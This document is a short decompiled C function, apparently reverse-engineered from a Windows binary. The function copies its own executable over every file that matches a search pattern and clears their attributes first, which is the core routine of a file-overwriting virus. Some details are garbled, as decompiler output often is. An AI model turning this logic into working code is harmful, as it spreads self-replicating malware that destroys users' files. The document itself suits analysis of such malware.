extern char g_6c2140;

int VM_1()
{
    unsigned int *v0;  // [bp-0x394]
    char v5;  // [bp-0x360]
    char v6;  // [bp-0x35c]
    char v7;  // [bp-0x330]
    char v8;  // [bp-0x10c]
    unsigned int v9;  // [bp-0x8]
    unsigned int *v11;  // eax
    unsigned int v13;  // eax
    unsigned int v14;  // eax

    v9 = 3141592654 ^ &v5;
    GetModuleFileNameW(NULL, &v8, 0x100);
    v11 = FindFirstFileW(&g_6c2140, &v6);
    v0 = v11;
    if (v11 == -1)
    {
        security_check_cookie(v9 ^ &v5);
        return 1;
    }
    SetFileAttributesW(&v7, 128);
    while (true)
    {
        CopyFileW(&v8, &v7, 0);
        v13 = FindNextFileW(v0, &v6);
        if (!v13)
            break;
        SetFileAttributesW(&v7, 128);
    }
    v14 = security_check_cookie(3141592654);
    return v14;
}
